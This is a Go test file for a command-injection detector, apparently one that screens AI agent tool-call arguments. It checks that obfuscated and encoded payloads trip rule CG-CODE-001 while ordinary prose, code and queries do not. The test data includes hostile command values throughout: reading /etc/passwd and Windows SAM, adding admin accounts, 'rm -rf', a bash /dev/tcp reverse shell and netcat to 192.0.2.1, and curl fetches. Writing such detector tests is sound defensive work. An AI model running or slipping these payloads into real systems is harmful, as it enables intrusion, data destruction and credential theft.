package detector

import (
	"encoding/base64"
	"slices"
	"strings"
	"testing"
	"time"
)

// A value that ends a command and adds one.
func TestInjection(t *testing.T) {
	for _, v := range []string{
		"; id", ";id;", "|id", "&& pwd", "& uname -a", "|| whoami", ";id\n", "%0aid", `\nid\n`, "'; id #", `" & ipconfig /all`, "; ID", ";\tid",
		"& net user hacker Password1 /ADD", "| net localgroup Administrators hacker /add", "&& netsh firewall set opmode disable",
		`; reg add "HKLM\System\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f`,
		`&& type C:\Windows\repair\SAM`, `| type %SYSTEMROOT%\repair\SYSTEM`, "; cat /etc/hosts", "& ping -n 30 127.0.0.1 &", "; sleep 10", "& timeout /t 10",
		// Behind an ordinary value, and in quotes it closes.
		"127.0.0.1; cat /etc/passwd", "report.txt;id", "x' ; rm -rf /srv/data ; '", `a" | nc 192.0.2.1 4444 "`, "a)|whoami",
		// Encoded, once and twice, and with the spaces of a form.
		"127.0.0.1%3Bcat%20/etc/passwd", "%253Bid", "+|+dir+c:%2f", `x\x3bid`,
		// Without a space, and with the name of the program hidden.
		"x;cat${IFS}/etc/passwd", "x;cat$IFS$9/etc/passwd", "|{cat,/etc/passwd}", ";w'h'oami", `;wh\oami`, ";who$@ami", ";/???/c?t /etc/passwd",
		";${PATH:0:1}bin${PATH:0:1}id", `;$'\x69\x64'`, ";a=id;$a", "|base64 -d", "; ./run.sh",
		// Windows.
		"& w^h^oami", "& %COMSPEC% /c dir", "| powershell -enc SQBFAFgA", "; iex(New-Object Net.WebClient)", "; Get-Process",
		// A program no list has, by its options.
		"; frobnicate --all", "10.0.0.1 | newtool -x 3",
		"||ping+-c+3+127.0.0.1", ";ls *", "x;find / -name id_rsa", ";bash -i >& /dev/tcp/192.0.2.1/443 0>&1", ";cat</etc/passwd", ";(id)",
		";env", ";expr 11 - 2;", ";ps aux", "|md5sum", ";{id,}", ";/usr/bin/w?oami", ";wh$1oami", ";ssh a@b.example", ";cd /tmp", "admin;whoami", "; if true; then id; fi",
	} {
		if ids := flagged(t, dirPrompt, v); !slices.Contains(ids, "CG-CODE-001") {
			t.Errorf("%q: %v, want CG-CODE-001", v, ids)
		}
		if !injection(v, "value") {
			t.Errorf("argument %q: no injection", v)
		}
		if injection(v, "command") {
			t.Errorf("%q: a separator is syntax in a command", v)
		}
	}
	for _, v := range []string{
		"8.8.8.8`id`", "`sleep 7`", "8.8.8.8$(id;echo x)", "$(curl http://192.0.2.1/x)", "x\nid\n", "x\ncat /etc/passwd\n", "report `wget 192.0.2.1`",
		"-oProxyCommand=touch /tmp/x", "--upload-pack=touch /tmp/x", "x > /var/www/html/x.php", "id | curl http://192.0.2.1", `"$(id)"`, "x$(</etc/passwd)",
	} {
		if !injection(v, "value") {
			t.Errorf("argument %q: no injection", v)
		}
		if ids := flagged(t, dirCall, arg("value", v)); !slices.Contains(ids, "CG-CODE-001") {
			t.Errorf("argument %q: %v, want CG-CODE-001", v, ids)
		}
	}
	// A command nobody can read as written, and one where a host belongs.
	for name, vs := range map[string][]string{
		"value": {
			"127.0.0.1&#59;id", "x&#x7C;cat /etc/passwd", "x&#59%3Bid", `x\` + "`id\\`" + `; id`, "\\$(curl http://192.0.2.1)",
			base64.StdEncoding.EncodeToString([]byte("curl http://192.0.2.1/x")), "Basic " + base64.StdEncoding.EncodeToString([]byte("ping -c 3 192.0.2.1\n")),
			base64.RawURLEncoding.EncodeToString([]byte("127.0.0.1; cat /etc/passwd?")), base64.StdEncoding.EncodeToString([]byte(base64.StdEncoding.EncodeToString([]byte("a;id")))),
		},
		"ip": {"cmd /c ipconfig", "ping -c 3 192.0.2.1", "/usr/bin/curl http://192.0.2.1"}, "Target_Host": {"nslookup x.example"}, "form.data[ip]": {"cmd /c ipconfig"},
	} {
		for _, v := range vs {
			if !injection(v, name) {
				t.Errorf("%s %q: no injection", name, v)
			}
			if ids := flagged(t, dirCall, arg(name, v)); !slices.Contains(ids, "CG-CODE-001") {
				t.Errorf("%s %q: %v, want CG-CODE-001", name, v, ids)
			}
		}
	}
	// Words and lines before the command excuse it only where they belong.
	for _, v := range []string{"the report of last week; cat /etc/passwd", "a\nb\nc\nd\n;id\n"} {
		if injection(v, "comment") {
			t.Errorf("%q: a text taken for a value", v)
		}
		for _, name := range []string{"host", "file_path", "input.repo", "urls[2].url"} {
			if !injection(v, name) {
				t.Errorf("%s %q: no injection", name, v)
			}
		}
	}
}

func TestNoInjection(t *testing.T) {
	for _, v := range []string{
		"id", "pwd", "type", "ls -la", "cat /etc/hosts", "| id |", "|dir|", "| id | name |", "| id | name |\n|---|---|\n| 1 | Tea |", "name|id", "user;id", "&id=3", "?a=1&id=3",
		"& type of tea", "; this is a comment", "| type | value |", "Tom & Ls", "&nbsp;", "&amp; id card", "- ls\n- pwd", "id\npwd", "; dir of the exhibition",
		"& net income rose by 3 percent", "; more /or less/", "50%", "%3b", ";", "&", "\n", ";-)", "; ping me when it is done", "; head over to the office", "; sleep well",
		// What an agent writes: prose, Markdown, addresses, expressions, records, programs.
		"Stop the service; then sort the list & file it", "salt & pepper | cut 3 slices", "He left; find out more at https://example.com/id",
		"The `id` column and the `type` field", "Run `npm install` before `npm test`", "See https://example.com/?q=ls&sort=name&id=7&cat=/a/b",
		`^(?:id|ls|cat)$`, `(foo|bar)\|baz;?`, "name;id;type\nAda;1;x", "a=1; id=3; path=/; Secure", "Mozilla/5.0 (X11; Linux x86_64; rv:140.0)",
		"color: red; top: 5px; cursor: pointer", "for (i = 0; i < 3; i++) { sort(x); }", "if (a && test(b)) print(id); exit()", "x = 1; print(id)",
		"Q&A; R&D", "AT&T | Host", "SELECT id FROM t; SELECT 2", "Docker & npm packages", "dogs, birds & cat food", "Python 3 | Java", "C++;Java;Go", "bash;zsh", "| java |", "the voice & echo effect", "/v1/*;/v2/*", "C++ & Go 1.20", "price: $5 | $10", "$HOME", "a -> b; b -> c",
		"<p>one</p> <a href=\"/x/y\">two</a>", "R&D budget (draft; final).xlsx", "Q1 & Q2 report.pdf", `{"a": "x; y", "b": 1}`, "2026-01-02 10:00:00 INFO start; id=7 | ok",
	} {
		for _, name := range []string{"", "value"} {
			if injection(v, name) {
				t.Errorf("%q as %q: taken for an injection", v, name)
			}
		}
	}
	for name, vs := range map[string][]string{
		// A name, a hash and a key are base64 too, and so is an ordinary text.
		"value": {
			"authentication", "src/components/main", "d41d8cd98f00b204e9800998ecf8427e", "Basic YWRhOnBhc3N3b3Jk", base64.StdEncoding.EncodeToString([]byte("the quick brown fox; see page 3")),
			"Tom &#38; Jerry", "it&#39;s here", "curl http://192.0.2.1/x", `the price is \$5 | \$10`,
		},
		"command": {base64.StdEncoding.EncodeToString([]byte("127.0.0.1; cat /etc/passwd"))}, "content": {base64.StdEncoding.EncodeToString([]byte("cd /srv && make"))},
		"host": {"example.com", "ftp.example.com", "192.0.2.1", "mail", "host example.com"}, "file": {"cat photo.jpg"}, "server": {"python3 server.py"}, "address": {"5 Cut Lane, Leeds", "Date Street 4"}, "port": {"8080"},
	} {
		for _, v := range vs {
			if injection(v, name) {
				t.Errorf("%s %q: taken for an injection", name, v)
			}
		}
	}
	// In the command argument of a shell tool it is a line of shell.
	if ids := flagged(t, dirCall, arg("command", "\npwd\n")); len(ids) != 0 {
		t.Errorf("a command: %v", ids)
	}
	for _, name := range []string{"cmd", "input.command", "run", "build_script", "code", "args[1]", "new_string", "edits[0].oldText"} {
		if injection("cd /srv && make -j4", name) {
			t.Errorf("%s: a command line taken for an injection", name)
		}
	}
	for _, v := range []string{"index=web status=500 | head 10", "Events | sort by time", "index=web | top -limit=5 url | sort -count"} {
		if injection(v, "search_query") {
			t.Errorf("%q: a query taken for an injection", v)
		}
	}
	if !injection("x | nc 192.0.2.1 4444", "query") {
		t.Error("a program behind a pipe in a query: no injection")
	}
	// A script or a page somebody writes to a file.
	if injection("#!/bin/sh\nset -e\ncd /srv && make\nid; ls -la\n", "content") {
		t.Error("a script taken for an injection")
	}
}

// The reader takes the names of programs from the rule set.
func TestProgramList(t *testing.T) {
	if n := len(listed()); n < 300 || !isProgram("curl") {
		t.Errorf("%d programs from the rule set", n)
	}
}

// The time grows with the length of the value and no faster.
func TestInjectionIsLinear(t *testing.T) {
	for _, unit := range []string{";", "$(", "`", "; a", ";'", `"$(`, "|{a,", "%3b", "%253b ", `\n`, "&x=1 ", "$IFS", ";a=1", "<(", "^", "x;y -", "\n;", "(;id|", ";ls -", "a ;id ", "a`ls -a`", "&#59;", "\\`", "Y3Vy"} {
		for _, name := range []string{"host", "value"} {
			took := func(n int) time.Duration {
				v := strings.Repeat(unit, n/len(unit))
				best := time.Hour
				for range 3 {
					start := time.Now()
					injection(v, name)
					best = min(best, time.Since(start))
				}
				return best
			}
			small, large := took(1<<15), took(1<<18)
			if large > 32*small+20*time.Millisecond {
				t.Errorf("%q as %s: %v for 32 KiB, %v for 256 KiB", unit, name, small, large)
			}
		}
	}
}

func FuzzInjection(f *testing.F) {
	for _, v := range []string{"; id", "$'\\x", "${IFS", "%25", "`$(", ";{a,b}", "\\", "$", "&#59;id", "YTtpZA==AAAA", "x > /etc/x", "^", "\"'"} {
		f.Add(v, "host")
	}
	f.Fuzz(func(t *testing.T, v, name string) {
		got := injection(v, name)
		if got != injection(v, name) {
			t.Error("two answers for one value")
		}
		if name != "" && !sinkArg(name) && !injection(v+"\n;id\n", "host") && !strings.ContainsAny(v, "'\"\\") {
			t.Errorf("%q hides a command on its own line", v)
		}
	})
}
